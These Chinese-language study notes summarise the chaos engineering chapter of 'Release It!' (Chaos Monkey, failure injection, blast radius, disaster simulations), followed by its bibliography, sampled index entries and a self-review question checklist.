> **Chaos Monkey 工具诞生于 Netflix 向 Amazon AWS 云基础设施和微服务架构迁移的过程中。随着服务增殖，工程师们发现：可用性可能被越来越多的组件所危及。除非他们找到一种办法让整个服务对组件故障免疫，否则他们就完了。**
> **所以每一个集群都需要自动伸缩、并能从任何实例的故障中恢复。但当"引入隐藏耦合"如此容易时，你怎么能确保每一个集群的每一次部署都保持健壮？**

> [!tip] 不是"二选一"，而是"两者都要"
> **这家公司的选择不是在"让组件更健壮"与"让整个系统更健壮"之间做二选一，而是两者都要（an "and"）。**
> - **他们会用稳定性模式让单个实例更可能存活。**
> - **但你不可能往一个实例里放任何数量的代码来阻止 AWS 终止那个实例！**
>
> **AWS 里的实例被终止的频率刚好高到"随着你扩展会成为一个大问题"，却又不高到"每个服务的每次部署都会被测试到"。基本上，Netflix 需要故障更频繁地发生，以便它们变得完全例行公事。**
> **（这是敏捷格言"如果它痛，就更频繁地做它"的一个例子。）**

> [!note] 猴子家族
> **其他猴子接踵而来：Latency Monkey、Janitor Monkey、Conformity Monkey，甚至 Chaos Kong。Netflix 已经把"Simian Army"开源了。**
> **由此，这家公司认识到：它创造的每一种新猴子都会提升它的整体可用性。第二点，正如 Heather Nakama 在第三届 Chaos Community Day 上指出的：人们真的很喜欢"猴子"这个词。**

> [!question] Opt In or Opt Out？（p329 边栏）
> **在 Netflix，混沌是一个 opt-out（选择退出）流程。这意味着生产里的每一个服务都会受到 Chaos Monkey 的关照。服务 Owner 可以获得豁免（waiver），但需要签字批准。**
> **那不只是一个纸面流程 —— 被豁免的服务会进入一个 Chaos Monkey 会去查询的数据库。被豁免带有污名（stigma）。工程管理团队会定期审查那份名单，并督促服务 Owner 去修好他们的东西。**
>
> **其他采纳混沌工程的公司选择了 opt-in（选择加入）方式。在 opt-in 环境里，采纳率远低于 opt-out。然而，对一个成熟的、根深蒂固的架构来说，那可能是唯一可行的办法 —— 可能根本就有太多脆弱性，无法一开始就到处跑混沌测试。**
>
> **当你把混沌引入一个组织时，考虑从 opt-in 开始。那会产生小得多的阻力，并允许你在转向 opt-out 模型之前宣传一些成功故事。**
> **另外，如果你一开始就用 opt-out，人们可能并不完全理解他们在退出什么。或者更确切地说：他们可能没有意识到，如果他们不回应那个 opt-out 但其实应该回应，事情会有多严重！**

#### 17.4 Adopting Your Own Monkey（p329）

> [!warning] Chaos Monkey 上线时，大多数开发者被它揭示出的漏洞数量震惊了
> **即使那些已经在生产里跑了很久的服务，也被发现有微妙的配置问题。其中一些的集群成员名册（cluster membership rosters）会无界增长：旧的 IP 地址会一直留在名单上，尽管那个 Owner 再也不会被看到。**
> **（或者更糟：如果那个 IP 回来了，它是以一个不同的服务的身份回来的！）**

**Prerequisites（p330）**

> [!warning] 前提一：你的混沌工程努力不能杀死你的公司或你的客户
> **在某种意义上，Netflix 的日子比较好过：客户熟悉"如果第一次没成功就再按一次播放键"。除了把《怪奇物语》的结尾掐掉之外，他们几乎会原谅任何事情。**
> **如果你系统里每一个单独的请求都是不可取代地宝贵的，那么混沌工程就不是适合你的方法。**
> **混沌工程的全部要点就是：为了学习系统如何坏掉而扰乱它。你必须能够在不破产的情况下破坏系统！**

> [!tip] 其余四个前提
> 1. **你需要一种限制混沌测试暴露面的方法。** 人们谈论 **"爆炸半径（blast radius）"** —— 意思是坏体验的量级，既包括"受影响客户的绝对数量"，也包括"他们被打断的程度"。
>    **为了把爆炸半径控制在手里，你常常想基于一组标准来挑选"受害者（victims）"。开始时可以简单到"每第 10,000 个请求会失败"，但你很快就需要更精细的选择与控制。**
> 2. **你需要一种方法，把一个用户和一个请求追踪（trace）穿过多层系统，并判断整个请求最终是否成功。**
>    **那个 trace 有两个用途：如果请求成功了，那你就在系统里发现了一些冗余或健壮性 —— trace 会告诉你冗余是在哪里救下了这个请求；如果请求失败了，trace 也会向你展示那是在哪里发生的。**
> 3. **你还必须知道"健康"长什么样，以及是从什么视角看的。**
>    **你的监控好到能分辨"欧洲用户的失败率从 0.01% 升到 0.02%，而南美没有"吗？**
>    **要警惕：当事情变得诡异时，测量本身可能会失效 —— 尤其当监控与生产流量共享同一套网络基础设施时。**
>    **另外，正如 Honeycomb.io 的 CEO Charity Majors 所说："如果你有一整面墙的绿色仪表盘，那意味着你的监控工具还不够好。"** —— **总有某种诡异的事情正在发生。**
> 4. **最后，确保你有一个恢复计划。当你关掉混沌时，系统可能不会自动回到健康状态。所以你需要知道：测试结束时该重启什么、断开什么、或者以别的方式清理什么。**

**Designing the Experiment（p331）**

> [!tip] 设计实验的四步
> **假设你已经有了很好的测量。你的 A/B 测试系统可以把一个请求标记为对照组或实验组的一部分。现在还没到"随机杀掉一些机器"的时候。首先你需要设计这个实验 —— 从一个假设（hypothesis）开始。**
>
> | 步骤 | 说明 |
> |---|---|
> | **1. 提出假设** | **Chaos Monkey 背后的假设是："集群化的服务应该不受实例故障的影响。"观察很快就证伪了那个假设。另一个假设可能是："应用即使在高延迟条件下也是响应迅速的。"** |
> | **2. 用"不变量（invariants）"来表述** | **在你形成假设时，用"你期望系统即使在湍流条件下也维持的不变量"来思考它。聚焦于外部可观察的行为，而不是内部。应该存在某种健康的**稳态**（steady state），系统作为整体维持着它。** |
> | **3. 先确认你现在就能判断那个稳态是否成立** | **一旦你有了假设，检查你是否现在就能分辨那个稳态是否成立。你可能需要回去调整测量。寻找像"网络交换机里的隐藏延迟"或"遗留应用之间丢失的 trace"这样的盲点。** |
> | **4. 想清楚什么证据会让你拒绝这个假设** | **某个请求类型上一个非零的失败率就够了吗？也许不够。如果那个请求是从你的组织之外发起的，你大概会有一些源于外部网络状况的失败（例如移动设备上被中止的连接）。你可能需要掸掉那些统计教科书上的灰尘，看看多大的变化才构成充分的证据。** |

**Injecting Chaos（p331）**

> [!note] 三类注入（injection）
> **下一步是应用你对系统的知识来注入混沌。你对系统的结构了解得足够好，可以猜出：在哪里你可以杀掉一个实例、加一些延迟、或让一次服务调用失败。这些都是"注入"。**
>
> | 注入类型 | 机制 | 能发现什么 |
> |---|---|--|
> | **Killing instances（Chaos Monkey）** | **杀掉某个自动伸缩集群的一个实例** | **最基本、最粗糙的一种注入。它绝对会找到你系统里的弱点，但这不是故事的终点。** |
> | **Adding latency（Latency Monkey）** | **给调用增加延迟** | **找到另外两类弱点：① 有些服务只是超时并报错，而它们本应有一个有用的 fallback；② 有些服务有未被发现的竞态条件（race conditions），只有在响应以不同于 usual 的顺序到达时才会显现。** |
> | **Failing service-to-service calls（FIT）** | **让任意一次"服务到服务"的调用失败** | **当你有很深的调用树时，你的系统可能对"失去一整个服务"是脆弱的。Netflix 用 failure injection testing（FIT）来注入更微妙的失败。** |
>
> **注意：这里的 FIT 与 p263 Nonbreaking API Changes 里那个"framework for integrated testing"的 FIT 不是同一个。**
>
> **FIT 的做法是：在入向边缘（例如一个 API 网关）给一个请求打上一个 cookie，意思是"在这条链路的下游，当服务 G 调用服务 H 时，这个请求会失败"。**
> **然后，在 G 本该向 H 发起请求的那个调用点上，它查看那个 cookie，看到这次调用被标记为失败，于是把它报告为失败 —— 甚至根本不发出那个请求。**
> **（Netflix 对它所有的出向服务调用使用一个共同的框架，所以它有办法传播这个 cookie 并统一地处理它。）**

> [!info] 真实故事：Introducing Chaos to Your Neighbors（p332 边栏，作者 Nora Jones）
> **我在一家全新的电商初创公司被聘为第一个、也是唯一一个做内部工具和开发者生产力的人，那正是一个关键时期。我们刚上线站点，我们一天发布多次代码，更不用说我们的市场团队表现极佳，所以我们从第一天起就已经有多位客户期待站点有扎实的性能和可用性。**
>
> **闪电般的功能开发速度导致了测试的缺乏和普遍的小心不足，这最终在某些时候造成了不理想（读作：周六凌晨四点被叫醒）的危险局面。在我入职这家公司大约两周时，我的经理问我能不能开始试验混沌工程，以帮助在这些问题演变成重大宕机之前发现它们。**
>
> **考虑到我是公司新人、还不认识所有同事，我以给所有开发者和业务 Owner 发一封邮件来启动这件事：告知他们我们开始在 QA 里实施混沌工程，如果他们认为自己的服务"对混沌不安全"请告诉我，他们可以在第一轮选择退出。我没有收到多少回应。等了并催了两周之后，我假定沉默意味着同意，然后放出了我的混沌大军。**
>
> **结果我们把 QA 搞挂了一周，而我基本上因此认识了在这家公司工作的每一个人。**
> **这个故事的寓意是：混沌工程是一种认识新同事的快捷方式 —— 但不是一种好的方式。谨慎行事，精细地控制你的失败，尤其当这是你第一次启用混沌的时候。**

**Targeting Chaos（p333）**

> [!tip] 从随机开始，但要认清它最终是一个搜索问题
> **你当然可以使用随机性。这就是 Chaos Monkey 的工作方式：它随机挑一个集群，随机挑一个实例，杀掉它。如果你刚开始做混沌工程，那么随机选择和任何其他流程一样好。大多数软件有如此多的问题，以至于朝随机目标开枪都能挖出一些令人警觉的东西。**
>
> **一旦容易的部分被修好了，你会开始看到：这是一个搜索问题。你在寻找"导致失败的故障（faults that lead to failures）"。许多故障并不会导致失败。事实上，在任何给定的一天里，大多数故障并不会导致失败。**（本章后面会详述。）
> **当你往"服务到服务"的调用里注入故障时，你是在搜索那些关键的调用。像任何搜索问题一样，我们必须面对维度灾难（challenge of dimensionality）。**

> [!warning] 一个随机搜索无能为力的例子
> **假设有一个伙伴数据加载流程，每周二运行。在那个流程的某个部分发生故障，会导致数据库里出现坏数据。后来，当用那些数据来呈现一个 API 响应时，一个服务抛出异常并返回一个 500 响应码。**
> **你通过随机搜索发现这个问题的可能性有多大？不大。**
>
> **随机性在初期工作良好，因为故障的搜索空间是稠密的。随着你推进，搜索空间变得更稀疏，但不是均匀的。某些服务、某些网络分段、以及某些"状态与请求"的组合仍然会有潜伏的致命 bug。**
> **但想象一下：试图穷尽地搜索一个 $2n$ 维空间，其中 $n$ 是服务到服务的调用数。在最坏情况下，如果你有 $x$ 个服务，可能存在 $2^{2x}$ 个可注入的故障！**

> [!note] 解法：人类 + 溯因推理
> **在某个点上，我们不能只依赖随机性。我们需要一种设计"更有针对性的注入"的方法。人类可以通过思考"一个成功的请求是如何工作的"来做到这一点。**
> **一个顶层请求会生成一整棵支持它的调用树。踢掉其中一根支柱，那个请求可能成功，也可能失败。无论哪种，我们都学到了一些东西。**
>
> **这就是为什么研究"故障发生但没有失败"的所有那些时刻很重要：系统做了某些事情来阻止那个故障变成失败。我们应该从那些快乐的结局中学习，就像我们从负面结局中学习一样。**
>
> **作为人类，我们把对系统的知识与溯因推理（abductive reasoning）和模式匹配结合起来应用。计算机不擅长那个，所以在挑选混沌目标时我们仍然有优势。**

> [!info] Cunning Malevolent Intelligence（p334 边栏）
> **加州大学圣克鲁兹分校的研究者 Peter Alvaro 研究的原理是：通过观察系统"做得好"的事情，来学习如何破坏它。**
>
> **它从采集正常工作负载的 trace 开始。那份工作负载会承受生产运营的日常压力，但它没有被混沌工程刻意扰动（至少还没有）。**
>
> **利用那些 trace，可以建立一个关于"某类请求需要哪些服务"的推断数据库。那看起来像一张图，所以我们可以用图算法来找到"可以用一个实验平台去切断的链接"。**
> **一旦那条链接被切断，我们可能发现那个请求继续成功 —— 也许存在一个次级服务，于是我们看到了一条此前不活跃的新调用。那会被录入数据库，就像我们人类会了解到那份冗余一样。也可能不存在次级调用，但我们只是学到：我们切断的那条链接毕竟没那么关键。**
>
> **这个过程的几次迭代能大幅收窄搜索空间。Peter 把这称为构建一个"狡诈的恶意智能（cunning malevolent intelligence）"。它能显著减少运行有产出的混沌测试所需的时间。**

**Automate and Repeat（p334）**

> [!question] 到目前为止这听起来像一门工程实验课。一个叫"混沌"的东西难道不该是有趣和刺激的吗？
> **不！在最好的情况下，它完全无聊 —— 因为系统就这么一如既往地跑着。**
>
> **假设我们确实发现了一个脆弱点，那么在恢复阶段事情大概至少会有一点点刺激。当你发现一个弱点时，你会想做两件事：**
> 1. **修好那个具体的弱点实例。**
> 2. **看看你系统的其他部分是否容易受到同一类问题的影响。**

> [!tip] 自动化 + 节制（moderation）
> **带着一个已知的脆弱性类别，是时候找到一种自动化测试的方法了。**
> **随自动化而来的是节制。存在"混沌过多"这回事：**
> - **如果新的注入会杀掉实例，它大概不应该杀掉一个集群里的最后一个实例。**
> - **如果这个注入模拟的是"从服务 G 到服务 H"的一次请求失败，那么同时让"从 G 到它在 H 不工作时所用的每一个 fallback"的请求都失败，是没有意义的！**
>
> **那些有专门混沌工程团队的公司都在构建平台，让它们决定：施加多少混沌、何时施加、施加给谁、以及哪些服务是禁区。这些平台确保不会有一个可怜的客户被同时标记给所有实验！**
> **例如，Netflix 把它的叫做 "Chaos Automation Platform"（ChAP）。**
>
> **平台对"施加什么注入、何时施加"做决策，但它通常把"如何施加"留给某个现成的工具。Ansible 是一个流行的选择，因为它不需要在被瞄准的节点上装一个特殊的 agent。**
> **平台还需要把它的测试报告给监控系统，这样你就能把测试事件与生产行为的变化关联起来。**

#### 17.5 Disaster Simulations（p335）

> [!abstract] 混沌不总是关于软件里的故障
> **我们组织里的人身上也会发生事情。你组织里的每一个人都是会死的、会犯错的。人会生病。会骨折。会有家庭紧急情况。有时他们干脆不打招呼就辞职。自然灾害甚至可以让一栋楼或一整座城市变得无法进入。**
> **当你的单点故障每天晚上回家时，会发生什么？**
>
> **高可靠性组织使用演练和模拟，来在它们"人的那一侧"发现与"软件那一侧"相同种类的系统性弱点。**

> [!tip] 做法
> - **在大的尺度上，这可能是一次"业务连续性（business continuity）"演习，公司整体的一大部分都参与其中。也可以在更小的尺度上跑这些。**
> - **基本上，你规划一段时间，指定若干人被记为"丧失工作能力（incapacitated）"。然后看你能否照常营业。**
> - **你可以把它叫做"僵尸末日模拟（zombie apocalypse simulation）"来让它更有趣：随机挑出 50% 的人，告诉他们这一天被算作僵尸。他们不需要吃任何脑子，但他们必须远离工作，并且不回应任何沟通尝试。**
>
> **就像 Chaos Monkey 一样，最初几次跑这个模拟时，你会立刻发现一些"人在外时无法完成"的关键流程。也许某个系统需要某个只有一个人具备的特定角色；或者另一个人掌握着"如何配置一台虚拟交换机"的关键信息。**
> **在模拟期间，把这些记录为问题（issues）。模拟结束后，复查这些问题 —— 就像你对一次宕机做事后复盘一样。决定如何通过改进文档、改变角色、甚至把某个原先手工的流程自动化来纠正这些缺口。**

> [!warning] 两条安全提示
> 1. **在你第一次演练时，把故障注入与僵尸模拟结合起来大概不是个好主意。但在你知道"没有人也能熬过一天正常运营"之后，可以通过"在你处于 20% 僵尸状态时制造一个异常状况"来加大系统压力。**
> 2. **最后一条安全提示：确保你有一种中止演习的方法。确保那些僵尸知道一个暗号（code word），你可以用它来示意"这不是演习的一部分" —— 以防一个重大情况出现，而你从"学习机会"变成了"生存危机"。**

#### 17.6 Wrapping Up（p336）

> [!abstract] 全书最后一段
> **混沌工程始于悖论。稳定的系统变得脆弱。每当你背过身去，依赖就会悄悄潜入，失效模式就会增殖。**
> **我们需要把东西弄坏 —— 定期地、以半受控的方式 —— 来让软件以及构建软件的人变得更有韧性。**

---

## 附录：Bibliography 与 Index（p337–352）

> [!note] 参考书目（Bibliography, p337–338）—— 本书引用过的关键文献
> | 编号 | 文献 |
> |---|---|
> | **[AHV94]** | Serge Abiteboul, Richard Hull, Victor Vianu. *Foundations of Databases*. Addison-Wesley, 1994. |
> | **[BC00]** | Carliss Y. Baldwin, Kim B. Clark. *Design Rules*. MIT Press, 2000.（**模块化六算子**） |
> | **[Chi01]** | James R. Chiles. *Inviting Disaster: Lessons From the Edge of Technology*. Harper Business, 2001.（**止裂、三哩岛人因**） |
> | **[Fow03]** | Martin Fowler. *Patterns of Enterprise Application Architecture*. Addison-Wesley, 2003. |
> | **[FPK17]** | Neal Ford, Rebecca Parsons, Pat Kua. *Building Evolutionary Architectures*. O'Reilly, 2017.（**进化式架构定义**） |
> | **[Goe06]** | Brian Goetz. *Java Concurrency in Practice*. Addison-Wesley, 2006. |
> | **[Gol04]** | Eliyahu Goldratt. *The Goal*. North River Press, 3rd ed., 2004. |
> | **[HF10]** | Jez Humble, David Farley. *Continuous Delivery*. Addison-Wesley, 2010.（**Canary / Blue-Green 部署**） |
> | **[HMO14]** | Jez Humble, Joanne Molesky, Barry O'Reilly. *Lean Enterprise*. O'Reilly, 2014. |
> | **[KDWH16]** | Gene Kim, Patrick Debois, John Willis, Jez Humble. *The DevOps Handbook*. IT Revolution Press, 2016. |
> | **[Ken98]** | William Kent. *Data and Reality*. 1st Books, 1998. |
> | **[Koz05]** | Charles Kozierok. *The TCP/IP Guide*. No Starch Press, 2005. |
> | **[LW93]** | Barbara Liskov, J. Wing. "Family Values: A Behavioral Notion Of Subtyping". 1993.（**Liskov 替换原则**） |
> | **[Pet92]** | Henry Petroski. *The Evolution of Useful Things*. Alfred A. Knopf, 1992.（**"Form follows failure"**） |
> | **[PP03]** | Mary & Tom Poppendieck. *Lean Software Development*. Addison-Wesley, 2003. |
> | **[Rei09]** | Donald G. Reinertsen. *The Principles of Product Development Flow*. Celeritas Publishing, 2009. |
> | **[She97]** | Michael Shermer. *Why People Believe Weird Things*. W.H. Freeman, 1997.（**模式检测与迷信**） |
> | **[Sid11]** | Sidney Dekker. *Drift Into Failure*. CRC Press, 2011.（**漂向失败**） |
> | **[Ste93]** | W. Richard Stevens. *TCP/IP Illustrated, Volume 1*. Addison-Wesley, 1993. |
> | **[Tal12]** | Nassim Nicholas Taleb. *Antifragile*. Random House, 2012. |
> | **[VCK96]** | John Vlissides, James O. Coplien, Norman L. Kerth. *Pattern Languages of Program Design 2*. Addison-Wesley, 1996. |
> | **[Wei88]** | Gerald M. Weinberg. *General Principles of System Design*. Dorset House, 1988.（**基本调节器悖论**） |

> [!info] 索引（Index, p339–352）
> 原书索引极详尽，是按主题反查的最佳工具。**几个值得记住的索引条目形态**（可看出全书的关注点分布）：
> - `12-factor app, 150–151`；`5 a.m. problem, 38–43`
> - `503 Service Unavailable response code` → **back pressure 122 / handshaking 111 / load shedding 120, 184**（**一个状态码横跨三种模式 —— 值得记住**）
> - `403 Authentication Required response code` → **information leakage 224**
> - `202 response code` → **背压 122**
> - `adaptation, 289–324`（**最长的一条，覆盖整个第 16 章**）
> - `actors` → **back pressure 121 / let it crash pattern 108–111**

---

## 复习检查清单

> [!tip] 使用方式
> 下面是 **30 道自检题**，覆盖全书四个部分。**不看笔记能答出要点即为掌握；答不出的条目回翻对应页码。**

**Part I — 稳定性（Ch1–Ch5）**

1. **说出 Fault / Error / Failure 三者的区别，以及"止裂（crackstopper）"在系统中的对应物是什么？**（p26–27）
2. **第 2 章航空公司宕机事故中，真正的"铁证"是哪段代码？为什么 `stmt.close()` 抛出 `SQLException` 会导致连接泄漏？连接池是 LIFO 还是 FIFO，这如何放大了故障？**（p18–22）
3. **12 个稳定性反模式，你能一次列全吗？**（Integration Points、Chain Reactions、Cascading Failures、Users、Blocked Threads、Self-Denial、Scaling Effects、Unbalanced Capacities、Dogpile、Force Multiplier、Slow Responses、Unbounded Result Sets）
4. **Integration Point 故障的三种常见形态（socket / HTTP / 厂商 API 库）各有哪些具体防御？"5 a.m. problem" 的机制是什么？**（p35–45）
5. **Blocked Threads 反模式的定位方法是什么？为什么"缓存"既可以是解药也可以是毒药？**（p64–67）
6. **Unbalanced Capacities 的经典数字是什么（前端 : 后端线程数）？**（p75–77）
7. **Unbounded Result Sets 在四种数据库里的写法分别是什么（`TOP` / `rownum` / `LIMIT`）？**（p86–90）
8. **12 个稳定性模式，你能一次列全吗？**（Timeouts、Circuit Breaker、Bulkheads、Steady State、Fail Fast、Let It Crash、Handshaking、Test Harnesses、Decoupling Middleware、Shed Load、Create Back Pressure、Governor）
9. **为什么 RMI 无法真正超时？`tcp_retries2` 默认值是多少，在 Linux 2.6 上对应多久？**（p37、p91–95）
10. **断路器 的三态如何转换？为什么"故障密度"优于"故障计数"？漏桶（leaky bucket）在其中扮演什么角色？**（p95–98）
11. **舱壁 的四种粒度是什么？线程组 / CPU 亲和性 / 服务器与 VM / 服务农场分别隔离什么？**（p98–101）
12. **稳态 的微分表达式是什么？数据清除与日志轮转为什么是"稳定性"问题而不是"运维琐事"？**（p101–105）
13. **Test Harness 的 13 种模拟故障模式，你能说出几种？基于端口的恶意（10200/10201/10202）分别模拟什么？**（p113–117）
14. **Shed Load 与 Create Back Pressure 的分界线在哪里？HTTP 503 与 202 各对应哪一个？**（p119–123）
15. **Governor 的 U 形响应曲线是什么？为什么"关闭"与"启动"是不对称的？**（p123–125）

**Part II — 为生产而设计（Ch6–Ch11）**

16. **第 6 章黑色星期五事故中，线程数的错配比例是多少？最终的修复（资源池 max=0）说明了什么？**（p129–139）
17. **VLAN 与 VXLAN 的位数与容量分别是多少？为什么 VXLAN 能做到 1600 万以上？**（p150）
18. **为什么 VM 上的时钟既非单调也非顺序？正确的做法是什么？**（p147–148）
19. **容器的四个约束是什么？为什么作者要求容器"总启动时间目标一秒"？**（p149–153）
20. **术语六件套：Service / Instance / Executable / Process / Installation / Deployment 分别是什么？**（p155–156）
21. **"层层抹灰"式配置管理的两大硬伤是什么？不可变基础设施如何用一张图反驳它？**（p158–160）
22. **ZooKeeper / etcd 作为配置服务的四条风险是什么？作者的最终建议是什么？**（p161、p206–207）
23. **"Voodoo Operations" 案例里那条 debug 消息是什么？它如何导致运维团队做了六个月的每周数据库 failover？**（p167–168）
24. **健康检查至少应报告哪五项？**（p169）
25. **listen queue 长度的启发式公式是什么？`residence time` 与"只测处理时间"的错误有何关系？**（p184）
26. **利特尔法则 $L = \lambda W$ 在"socket 数量 vs 吞吐"这一节是如何应用的？什么叫 "going nonlinear"？**（p182–183）
27. **OWASP Top 10（2017 RC1 版）十项，你能列全吗？其中"404 vs 403"的信息泄露陷阱是什么？**（p216–233）
28. **最小权限原则在容器语境下的唯一例外是什么？容器镜像为什么必须当作"易腐商品"？**（p231）

**Part III — 交付（Ch12–Ch14）**

29. **第 12 章那次部署的成本是多少？频率是多少？为什么"部署大小 ↔ 风险"是一个恶性循环，出口在哪？**（p238、p246）
30. **"trickle, then batch" 迁移策略的三个步骤是什么？它的唯一主要限制是什么？**（p254–255）
31. **Postel 健壮性原则的原文是什么？它对"请求"与"响应"造成的不对称是什么？**（p263–265）
32. **四种 API 版本化方案（URL 前缀 / Accept 头 / 自定义头 / 请求体字段）各自的优劣？作者选哪个，为什么？**（p269）

**Part IV — 系统性问题（Ch15–Ch17）**

33. **第 15 章站点崩溃的时间线（9:05 / 9:10 / 9:30 各多少会话）？真凶是什么？三类"噪音源"是什么？**（p278–285）
34. **康威定律 的原文是什么？它在"规定性模式"和"描述性模式"下分别怎么用？**（p279）
35. **"双披萨团队"真正要减少的是什么？为什么"需要协调的部署"是强耦合的警告信号？**（p298–299）
36. **Baldwin & Clark 的六个模块化算子是什么？其中哪一种在"故障隔离"上真正闪光？**（p308–312）
37. **URL 二重性是什么？它如何把"两个数据库"变成"多个数据库"？**（p318–320）
38. **"服务应颁发自己的标识符"的两个理由是什么？Policy Proxy 解决什么问题？**（p316–318）
39. **混沌工程的四条前提是什么？"爆炸半径"指什么？**（p330）
40. **Chaos Monkey / Latency Monkey / FIT 分别注入什么？为什么"opt-in 起步"比"opt-out 起步"阻力小？**（p328–332）

> [!warning] 三条必须内化的元结论
> 1. **每一个失败的系统，都是从某处的队列开始积压的。**（p182）
> 2. **发布是软件真正生命的开始；在那之前的一切都是妊娠期。**（p324）
> 3. **稳定的系统变得脆弱 —— 我们必须定期地、半受控地把东西弄坏。**（p336）

## 相关笔记

> [!note] 可继续展开的方向（本库内可做横向链接的主题）
> - **断路器** · **超时** · **舱壁** · **稳态** · **背压** · [[限流]] · **握手**
> - **级联故障** · **无限结果集** · **Dogpile** · **连接池** · **优雅停机**
> - **容量规划** · **利特尔法则** · **控制平面** · **互联** · **进程** · **配置**
> - **故障** / **Fault** · **Error** · **Failure** · **止裂** · **混沌工程** · **适应性**
> - **安全** · **CQRS** · **康威定律**

> [!tip] 与本书直接相关的延伸阅读（原书 Bibliography 里的最优先四本）
> 1. **Chiles, *Inviting Disaster*（[Chi01]）** —— 裂纹传播与"止裂"概念的来源，也是人因工程（三哩岛）分析的基础。
> 2. **Petroski, *The Evolution of Useful Things*（[Pet92]）** —— "Form follows failure"。
> 3. **Humble & Farley, *Continuous Delivery*（[HF10]）** —— Canary / Blue-Green 部署模式的出处。
> 4. **Dekker, *Drift into Failure*（[Sid11]）** —— "漂向失败"三边界，混沌工程的思想源头之一。
>
> **另外两本与第 16 章强相关：Baldwin & Clark 的 *Design Rules*（模块化六算子）与 Ford/Parsons/Kua 的 *Building Evolutionary Architectures*（进化式架构）。**

> [!warning] 本笔记的已知缺口（如实标注）
> - **原书索引（p339–352）为逐条术语表，本笔记只做了极简抽样，未逐条展开。**
> - **第 11 章采用 OWASP Top 10 的 2017 Release Candidate 1，与正式发布的 2017 最终版清单不一致**（详见 11.1 开头的提示）。
> - **第 8 章导言提到实例需处理 "connection"，但正文小节只有 Code / Configuration / Transparency —— 连接管理实际落在第 9 章与第 5 章**（详见 8.4 的提示）。
> - **第 4 章 butterfly/spiderweb 的连接数表述、以及 4.8 的线程数（图中 450 vs 正文 75）存在原书不一致，已在对应位置标注。**

